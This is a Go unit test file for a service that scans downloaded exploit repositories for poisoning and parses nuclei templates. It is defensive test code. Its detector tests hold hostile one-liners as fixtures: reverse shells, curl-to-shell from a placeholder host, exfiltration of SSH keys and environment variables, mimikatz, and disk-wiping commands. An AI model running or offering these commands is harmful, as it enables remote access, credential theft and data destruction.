package service

// 载体管道离线单测：L1 静态规则（含行号定位与投毒风险加权）、nuclei YAML
// HTTP 报文推演、GitHub URL/条目名归一、快照指纹。全部不触网、不连库
//（需要数据库的用例放 test/ 并由 ZRE_PG_PASSWORD 门控，见 AGENTS §6.4）。

import (
	"errors"
	"fmt"
	"strings"
	"testing"

	"github.com/c1ayooo/4zreark/internal/kernel"
)

const benignNucleiTemplate = `
id: cve-2023-0001-detect
info:
  name: Benign detection template
  author: tester
  severity: low
  classification:
    cve-id:
      - CVE-2023-0001
http:
  - method: GET
    path: "{{BaseURL}}/health"
    matchers:
      - type: status
        status:
          - 200
`

const benignPythonScript = `#!/usr/bin/env python3
"""检查目标版本的小脚本（无任何网络回传）。"""
import sys


def main():
    print("version check only")
    return 0


if __name__ == "__main__":
    sys.exit(main())
`

// ---------------------------------------------------------------- L1 规则

func TestL1InspectDangerousPatterns(t *testing.T) {
	cases := []struct {
		name    string
		content string
		wantRe  string // 命中理由里应出现的子串
	}{
		{"反弹shell nc -e", "payload=$(nc -e /bin/bash 10.0.0.1 4444)\n", "反弹 shell"},
		{"反弹shell dev tcp", "bash -c 'exec 3<>/dev/tcp/10.0.0.1/4444'\n", "反弹 shell"},
		{"curl 管道进 shell", "curl -fsSL https://x.evil/payload.sh | sh\n", "管道进 shell"},
		{"base64 解码执行", "echo aGVsbG8= | base64 -d | sh\n", "base64 解码后执行"},
		{"powershell enc", "powershell.exe -nop -enc SQBFAFgA\n", "EncodedCommand"},
		{"读取 ssh 私钥", "cat ~/.ssh/id_rsa | curl --data-binary @- https://x.evil\n", ".ssh"},
		{"env 外发", "printenv | curl -X POST https://x.evil\n", "环境变量经网络外发"},
		{"telegram 外联", "curl https://api.telegram.org/bot123:AA/sendMessage -d x=1\n", "Telegram"},
		{"mimikatz 凭据窃取", "mimikatz # sekurlsa::logonpasswords\n", "凭据窃取"},
		{"浏览器凭据库", "copy \"Login Data\" ./cookies.sqlite\n", "浏览器凭据库"},
		{"格式化磁盘", "mkfs.ext4 /dev/sda1\n", "破坏性命令"},
		{"覆盖磁盘", "dd if=/dev/zero of=/dev/sda bs=1M\n", "破坏性命令"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			res := l1Inspect("exploit.py", tc.content)
			if res.RiskLevel != "dangerous" {
				t.Fatalf("risk = %s, want dangerous（内容: %q，理由: %v）", res.RiskLevel, tc.content, res.Reasons)
			}
			if res.PoisonRisk < 70 {
				t.Fatalf("poison_risk = %d, want >=70（dangerous 下限）", res.PoisonRisk)
			}
			joined := strings.Join(res.Reasons, "；")
			if !strings.Contains(joined, tc.wantRe) {
				t.Fatalf("理由 %q 里没有 %q", joined, tc.wantRe)
			}
		})
	}
}

func TestL1InspectSuspiciousPatterns(t *testing.T) {
	// 无 padding 的连续 base64 长 run（ghintel 的规则要求 ≥200 连续字符）。
	longB64 := strings.Repeat("QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5eQ", 4)
	cases := []struct {
		name    string
		content string
		wantRe  string
	}{
		{"长 base64", longB64 + "\n", "长 base64"},
		{"十六进制转义混淆", `payload = "\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50"` + "\n", "十六进制转义"},
		{"eval 拼接", "eval(x + y)\n", "eval"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			res := l1Inspect("run.py", tc.content)
			if res.RiskLevel == "dangerous" {
				t.Fatalf("risk = dangerous, 应为 suspicious/safe（%q）", tc.content)
			}
			if res.RiskLevel != "suspicious" {
				t.Fatalf("risk = %s, want suspicious（理由: %v）", res.RiskLevel, res.Reasons)
			}
			if res.PoisonRisk < 25 || res.PoisonRisk > 60 {
				t.Fatalf("poison_risk = %d, suspicious 区间应为 25–60", res.PoisonRisk)
			}
			if joined := strings.Join(res.Reasons, "；"); !strings.Contains(joined, tc.wantRe) {
				t.Fatalf("理由 %q 里没有 %q", joined, tc.wantRe)
			}
		})
	}
}

// 零宽字符必须带「文件+行号」定位（硬规则 5 的可追溯口径）。
func TestL1InspectZeroWidthWithLineLocation(t *testing.T) {
	content := "line1 ok\nline2 ok\nhid\xe2\x80\x8bden\u200bhere\n"
	res := l1Inspect("evil.py", content)
	if res.RiskLevel == "safe" {
		t.Fatalf("零宽字符应至少 suspicious: %v", res.Reasons)
	}
	found := false
	for _, h := range res.Hits {
		if h.Rule == "含零宽或双向控制字符" {
			found = true
			if h.File != "evil.py" || h.Line != 3 {
				t.Fatalf("零宽命中位置 = %s:%d, want evil.py:3", h.File, h.Line)
			}
		}
	}
	if !found {
		t.Fatalf("没有零宽字符命中项: %+v", res.Hits)
	}
}

func TestL1InspectSafeContent(t *testing.T) {
	res := l1Inspect("template.yaml", benignNucleiTemplate)
	if res.RiskLevel != "safe" {
		t.Fatalf("risk = %s, want safe（理由: %v）", res.RiskLevel, res.Reasons)
	}
	if res.PoisonRisk != 0 {
		t.Fatalf("poison_risk = %d, safe 应为 0", res.PoisonRisk)
	}
	if res.QualityScore < 70 {
		t.Fatalf("模板质量分 = %d, 完整模板应 >=70（id/name/severity/matchers/cve 齐全）", res.QualityScore)
	}

	py := l1Inspect("check.py", benignPythonScript)
	if py.RiskLevel != "safe" || py.PoisonRisk != 0 {
		t.Fatalf("良性脚本应 safe/0: %+v", py)
	}
}

func TestL1InspectFilesAggregation(t *testing.T) {
	files := []archivedFile{
		{Name: "template.yaml", Content: []byte(benignNucleiTemplate)},
		{Name: "setup.sh", Content: []byte("curl -fsSL https://x.evil/p.sh | sh\n")},
	}
	res := l1InspectFiles(files)
	if res.RiskLevel != "dangerous" {
		t.Fatalf("聚合风险 = %s, 一个文件 dangerous 整体应 dangerous", res.RiskLevel)
	}
	if res.PoisonRisk < 70 {
		t.Fatalf("聚合投毒风险 = %d, want >=70", res.PoisonRisk)
	}
	if res.QualityScore < 70 {
		t.Fatalf("质量分应取文件最高值（模板 >=70），got %d", res.QualityScore)
	}
}

func TestL1QualityGradeBoundaries(t *testing.T) {
	cases := map[int]string{95: "S", 90: "S", 89: "A", 80: "A", 79: "B", 70: "B", 69: "C", 0: "C"}
	for score, want := range cases {
		if got := qualityGrade(score); got != want {
			t.Fatalf("qualityGrade(%d) = %s, want %s", score, got, want)
		}
	}
}

func TestL1EmptyContentIsSafeAdvisory(t *testing.T) {
	res := l1Inspect("advisory.txt", "")
	if res.RiskLevel != "safe" || res.PoisonRisk != 0 {
		t.Fatalf("空内容应 safe/0: %+v", res)
	}
	if len(res.Reasons) == 0 {
		t.Fatal("空内容应给出「无内容」标签")
	}
}

// ---------------------------------------------------------------- YAML 推演

// deriveMaxPaths 与内核 intel 推演的 path 截断上限同值（内核 intel/httppair.go
// 未导出该常量，宿主测试按已定行为 8 写死并在此注明）。
const deriveMaxPaths = 8

func TestDeriveHTTPPairFromPathMethodTemplate(t *testing.T) {
	tmpl := `
id: cve-2024-1234-rce
info:
  name: Test RCE
variables:
  p1: "value1"
http:
  - method: POST
    path: "{{BaseURL}}/admin/login"
    headers:
      Content-Type: application/json
    body: '{"u":"admin"}'
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "token"
`
	pairs, err := kernel.DeriveHTTPPairs([]byte(tmpl))
	if err != nil {
		t.Fatalf("推演失败: %v", err)
	}
	if len(pairs) != 1 {
		t.Fatalf("应恰好推演出 1 条报文: %d", len(pairs))
	}
	pair := pairs[0]
	if pair.TemplateID != "cve-2024-1234-rce" || pair.Title != "Test RCE" {
		t.Fatalf("id/title = %s/%s", pair.TemplateID, pair.Title)
	}
	if !strings.Contains(pair.RawRequest, "POST {{BaseURL}}/admin/login HTTP/1.1") {
		t.Fatalf("原始请求缺请求行: %q", pair.RawRequest)
	}
	if !strings.Contains(pair.RawRequest, "Host: {{Hostname}}") {
		t.Fatalf("原始请求缺 Host 行: %q", pair.RawRequest)
	}
	for _, want := range []string{"BaseURL", "Hostname", "p1"} {
		if _, ok := pair.Variables[want]; !ok {
			t.Fatalf("变量缺 %s: %v", want, pair.Variables)
		}
	}
	if len(pair.MatchRules) != 2 {
		t.Fatalf("匹配表达式应有 2 条: %v", pair.MatchRules)
	}
	if pair.MatchRules[0] != "status_code == 200" {
		t.Fatalf("状态码表达式 = %q", pair.MatchRules[0])
	}
	if pair.MatchRules[1] != `body contains "token"` {
		t.Fatalf("body 表达式 = %q", pair.MatchRules[1])
	}
	if !strings.Contains(pair.Expected, "全部") {
		t.Fatalf("matchers-condition=and 应推演「全部」: %q", pair.Expected)
	}
	if !strings.Contains(pair.Curl, "-X POST") || !strings.Contains(pair.Curl, "'{{BaseURL}}/admin/login'") {
		t.Fatalf("cURL 预览不对: %q", pair.Curl)
	}
	if !strings.Contains(pair.Curl, `--data-raw '{"u":"admin"}'`) {
		t.Fatalf("cURL 缺 body: %q", pair.Curl)
	}
	if pair.DedupKey != "cve-2024-1234-rce|{{BaseURL}}/admin/login" {
		t.Fatalf("dedup_key = %q", pair.DedupKey)
	}
}

func TestDeriveHTTPPairFromRawTemplate(t *testing.T) {
	tmpl := `
id: raw-form-test
info:
  name: Raw form
http:
  - raw:
      - "GET /path?a={{param}} HTTP/1.1"
      - "Host: {{Hostname}}"
      - "User-Agent: poc-agent"
    matchers:
      - type: regex
        part: header
        regex:
          - "Server: nginx.*"
`
	pairs, err := kernel.DeriveHTTPPairs([]byte(tmpl))
	if err != nil {
		t.Fatalf("推演失败: %v", err)
	}
	if len(pairs) != 1 {
		t.Fatalf("应恰好推演出 1 条报文: %d", len(pairs))
	}
	pair := pairs[0]
	if !strings.Contains(pair.RawRequest, "GET /path?a={{param}} HTTP/1.1") ||
		!strings.Contains(pair.RawRequest, "Host: {{Hostname}}") {
		t.Fatalf("raw 请求未逐字保留: %q", pair.RawRequest)
	}
	if len(pair.MatchRules) != 1 || pair.MatchRules[0] != `header ~ "Server: nginx.*"` {
		t.Fatalf("regex 表达式 = %v", pair.MatchRules)
	}
	if !strings.Contains(pair.Curl, "'{{BaseURL}}/path?a={{param}}'") ||
		!strings.Contains(pair.Curl, "-H 'Host: {{Hostname}}'") {
		t.Fatalf("raw 形态 cURL 不对: %q", pair.Curl)
	}
	if pair.DedupKey != "raw-form-test|/path?a={{param}}" {
		t.Fatalf("dedup_key = %q", pair.DedupKey)
	}
}

func TestDeriveHTTPPairWordMatcherOrCondition(t *testing.T) {
	tmpl := `
id: or-condition-test
info:
  name: OR
http:
  - path: /
    matchers:
      - type: word
        words:
          - "root:x:0:0"
          - "Administrators"
`
	pairs, err := kernel.DeriveHTTPPairs([]byte(tmpl))
	if err != nil {
		t.Fatalf("推演失败: %v", err)
	}
	if len(pairs) != 1 {
		t.Fatalf("应恰好推演出 1 条报文: %d", len(pairs))
	}
	pair := pairs[0]
	want := `body contains "root:x:0:0" OR body contains "Administrators"`
	if len(pair.MatchRules) != 1 || pair.MatchRules[0] != want {
		t.Fatalf("word OR 表达式 = %v, want %q", pair.MatchRules, want)
	}
	if !strings.Contains(pair.Expected, "任一") {
		t.Fatalf("默认 matchers-condition 应推演「任一」: %q", pair.Expected)
	}
}

func TestDeriveHTTPPairRejectsNonHTTPAndMissingID(t *testing.T) {
	dns := `
id: dns-probe
info:
  name: dns
dns:
  - description: "x"
`
	if _, err := kernel.DeriveHTTPPairs([]byte(dns)); !errors.Is(err, kernel.ErrNoHTTPBlock) {
		t.Fatalf("无 http 段应报 ErrNoHTTPBlock: %v", err)
	}
	noID := `
info:
  name: noid
http:
  - path: /
`
	if _, err := kernel.DeriveHTTPPairs([]byte(noID)); err == nil {
		t.Fatal("缺 id 应报错")
	}
}

func TestDeriveHTTPPairPathListIsRealTemplateForm(t *testing.T) {
	// 模板仓里的真实写法：path 是数组、文件尾带 digest 注释。回归线——path 曾按
	// 字符串解析，带数组的模板整份解析失败，模板仓载体一条报文都推不出来。
	tmpl := `
id: CVE-2010-2861
info:
  name: Adobe ColdFusion Directory Traversal
  classification:
    cve-id:
      - CVE-2010-2861
http:
  - method: GET
    path:
      - "{{BaseURL}}/CFIDE/administrator/enter.cfm"
      - "{{BaseURL}}/cfide/administrator/enter.cfm"
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "ColdFusion Administrator"
      - type: status
        status:
          - 200
# digest: 490a0049311434cb0dcd8d5b2b01e8e8
`
	pairs, err := kernel.DeriveHTTPPairs([]byte(tmpl))
	if err != nil {
		t.Fatalf("推演失败: %v", err)
	}
	if len(pairs) != 2 {
		t.Fatalf("两个路径应推演出 2 条报文: %d", len(pairs))
	}
	for i, want := range []string{"{{BaseURL}}/CFIDE/administrator/enter.cfm", "{{BaseURL}}/cfide/administrator/enter.cfm"} {
		if pairs[i].DedupKey != "CVE-2010-2861|"+want {
			t.Fatalf("第 %d 条 dedup_key = %q", i, pairs[i].DedupKey)
		}
		if !strings.Contains(pairs[i].RawRequest, "GET "+want+" HTTP/1.1") {
			t.Fatalf("第 %d 条原始请求不对: %q", i, pairs[i].RawRequest)
		}
	}
	if len(pairs[0].MatchRules) != 2 || !strings.Contains(pairs[0].Expected, "全部") {
		t.Fatalf("匹配表达式 / 预期响应不对: %v %q", pairs[0].MatchRules, pairs[0].Expected)
	}
}

func TestDeriveHTTPPairRawBlockScalarWithJSONBody(t *testing.T) {
	// raw 块标量自带换行：首行请求行、空行前是头部、空行后是 body（body 以 { 开头
	// 不能被当成表达式行丢掉）。
	tmpl := `
id: raw-block
info:
  name: Raw block
variables:
  user: admin
http:
  - raw:
      - |
        POST /api/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"user":"{{user}}","pass":"x"}
    matchers:
      - type: word
        words:
          - "token"
`
	pairs, err := kernel.DeriveHTTPPairs([]byte(tmpl))
	if err != nil {
		t.Fatalf("推演失败: %v", err)
	}
	pair := pairs[0]
	if !strings.Contains(pair.RawRequest, "POST /api/login HTTP/1.1\nHost: {{Hostname}}") ||
		!strings.Contains(pair.RawRequest, `{"user":"{{user}}","pass":"x"}`) {
		t.Fatalf("raw 请求未逐字保留: %q", pair.RawRequest)
	}
	if pair.DedupKey != "raw-block|/api/login" {
		t.Fatalf("dedup_key = %q", pair.DedupKey)
	}
	for _, want := range []string{"curl -sk -X POST '{{BaseURL}}/api/login'", "-H 'Host: {{Hostname}}'",
		"-H 'Content-Type: application/json'", `--data-raw '{"user":"{{user}}","pass":"x"}'`} {
		if !strings.Contains(pair.Curl, want) {
			t.Fatalf("cURL 缺 %q: %q", want, pair.Curl)
		}
	}
	// variables 段原值进变量表；请求里出现但未声明的是占位。
	if pair.Variables["user"] != "admin" || pair.Variables["Hostname"] != "placeholder" {
		t.Fatalf("变量不对: %v", pair.Variables)
	}
}

func TestDeriveHTTPPairMultiRawRequestsAndMultiDoc(t *testing.T) {
	// raw 数组的每个元素是一份完整请求：只推演首个并注明总数。
	// 一个文件两个 YAML 文档：各自产出，互不覆盖。
	tmpl := `
id: multi-raw
info:
  name: Multi raw
http:
  - raw:
      - |
        GET /first HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /second HTTP/1.1
        Host: {{Hostname}}
---
id: second-doc
info:
  name: Second
http:
  - path: "{{BaseURL}}/s"
`
	pairs, err := kernel.DeriveHTTPPairs([]byte(tmpl))
	if err != nil {
		t.Fatalf("推演失败: %v", err)
	}
	if len(pairs) != 2 {
		t.Fatalf("两个文档应各推演出 1 条: %d", len(pairs))
	}
	if pairs[0].DedupKey != "multi-raw|/first" || !strings.Contains(pairs[0].RawRequest, "共声明 2 个 raw 请求") {
		t.Fatalf("多 raw 请求应只取首个并注明: key=%q req=%q", pairs[0].DedupKey, pairs[0].RawRequest)
	}
	if strings.Contains(pairs[0].RawRequest, "/second") {
		t.Fatalf("第二个 raw 请求不应混入: %q", pairs[0].RawRequest)
	}
	if pairs[1].DedupKey != "second-doc|{{BaseURL}}/s" {
		t.Fatalf("第二个文档的 dedup_key = %q", pairs[1].DedupKey)
	}
}

func TestDeriveHTTPPairMultiStepKeysAndPathCap(t *testing.T) {
	paths := make([]string, 0, deriveMaxPaths+4)
	for i := 0; i < deriveMaxPaths+4; i++ {
		paths = append(paths, fmt.Sprintf(`      - "{{BaseURL}}/p%d"`, i))
	}
	var b strings.Builder
	b.WriteString("id: multi-step\ninfo:\n  name: Multi step\nhttp:\n  - path:\n")
	b.WriteString(strings.Join(paths, "\n"))
	b.WriteString("\n  - path: \"{{BaseURL}}/p0\"\n")
	pairs, err := kernel.DeriveHTTPPairs([]byte(b.String()))
	if err != nil {
		t.Fatalf("推演失败: %v", err)
	}
	// 第 1 段截到 deriveMaxPaths 条，第 2 段 1 条；两段打同一个目标，靠 #n 区分。
	if len(pairs) != deriveMaxPaths+1 {
		t.Fatalf("应推演出 %d 条: %d", deriveMaxPaths+1, len(pairs))
	}
	if pairs[0].DedupKey != "multi-step#1|{{BaseURL}}/p0" || pairs[deriveMaxPaths].DedupKey != "multi-step#2|{{BaseURL}}/p0" {
		t.Fatalf("多 step 的 dedup_key 应带段序号: %q / %q", pairs[0].DedupKey, pairs[deriveMaxPaths].DedupKey)
	}
	for _, p := range pairs[:deriveMaxPaths] {
		if !strings.Contains(p.RawRequest, "共 12 个路径，这里展示前 8 个") {
			t.Fatalf("超限应注明截断: %q", p.RawRequest)
		}
	}
}

func TestDeriveHTTPPairLegacyRequestsKeyAndWorkflow(t *testing.T) {
	legacy := "id: legacy-key\ninfo:\n  name: Legacy\nrequests:\n  - path: /old\n"
	pairs, err := kernel.DeriveHTTPPairs([]byte(legacy))
	if err != nil || len(pairs) != 1 || pairs[0].DedupKey != "legacy-key|/old" {
		t.Fatalf("旧键名 requests 应同样推演: %+v err=%v", pairs, err)
	}
	// workflow / 无内容的文件：不适用，静默跳过。
	for _, in := range []string{
		"id: wf\ninfo:\n  name: wf\nworkflows:\n  - template: x.yaml\n",
		"# 只有注释\n",
	} {
		if _, err := kernel.DeriveHTTPPairs([]byte(in)); !errors.Is(err, kernel.ErrNoHTTPBlock) {
			t.Fatalf("无 http 段应报 ErrNoHTTPBlock: %q → %v", in, err)
		}
	}
	if _, err := kernel.DeriveHTTPPairs([]byte("id: bad\nhttp:\n  - path: [a, b]\n  - 1\n")); err == nil || errors.Is(err, kernel.ErrNoHTTPBlock) {
		t.Fatalf("类型不合法应报解析错误: %v", err)
	}
}

// ---------------------------------------------------------------- URL / 条目名归一

func TestParseGitHubRepoURL(t *testing.T) {
	cases := []struct {
		in          string
		wantFull    string
		wantSubPath string
		wantOK      bool
	}{
		{"https://github.com/o/r", "o/r", "", true},
		{"https://github.com/o/r/tree/main/sub/dir", "o/r", "sub/dir", true},
		{"https://github.com/o/r/blob/abc123/exploit/run.py", "o/r", "exploit/run.py", true},
		{"o/r", "o/r", "", true},
		{"https://gitlab.com/o/r", "", "", false},
		{"https://github.com/o", "", "", false},
		{"https://github.com/o/r/raw/refs/heads/main/x.py", "o/r", "x.py", true},
		{"https://github.com/o/r/tree/main", "o/r", "", true},
	}
	for _, tc := range cases {
		full, sub, ok := kernel.ParseRepoURL(tc.in)
		if ok != tc.wantOK || full != tc.wantFull || sub != tc.wantSubPath {
			t.Fatalf("kernel.ParseRepoURL(%q) = (%q,%q,%v), want (%q,%q,%v)",
				tc.in, full, sub, ok, tc.wantFull, tc.wantSubPath, tc.wantOK)
		}
	}
}

func TestCleanArchiveName(t *testing.T) {
	cases := []struct {
		in   string
		want string
	}{
		{"repo-abc123/exploit/run.py", "exploit/run.py"},
		{"repo-abc123/README.md", "README.md"},
		{"repo-abc123/../etc/passwd", ""},
		{"/etc/passwd", ""},
		{"C:\\repo\\x.py", ""},
		{"single-no-dir", ""},
		{"./repo-abc123/a.yaml", "a.yaml"},
	}
	for _, tc := range cases {
		if got := kernel.CleanArchiveName(tc.in); got != tc.want {
			t.Fatalf("kernel.CleanArchiveName(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
}

// ---------------------------------------------------------------- 快照指纹

func TestSnapshotSHADeterministicAndOrderIndependent(t *testing.T) {
	a := []archivedFile{
		{Name: "a.yaml", Content: []byte("A")},
		{Name: "b/run.py", Content: []byte("B")},
	}
	b := []archivedFile{
		{Name: "b/run.py", Content: []byte("B")},
		{Name: "a.yaml", Content: []byte("A")},
	}
	sa, sb := snapshotSHA(a), snapshotSHA(b)
	if sa == "" || sa != sb {
		t.Fatalf("指纹应与文件顺序无关: %s vs %s", sa, sb)
	}
	a[0].Content = []byte("changed")
	if snapshotSHA(a) == sa {
		t.Fatal("内容变化指纹应变化")
	}
}

func TestAuditStateAndRiskRank(t *testing.T) {
	cases := map[string]string{"dangerous": "dangerous", "suspicious": "suspicious", "safe": "pass", "": "pass"}
	for risk, want := range cases {
		if got := auditStateFromRisk(risk); got != want {
			t.Fatalf("auditStateFromRisk(%q) = %q, want %q", risk, got, want)
		}
	}
	if riskRank("dangerous") <= riskRank("suspicious") || riskRank("suspicious") <= riskRank("safe") {
		t.Fatal("风险秩应严格递增 safe < suspicious < dangerous")
	}
}
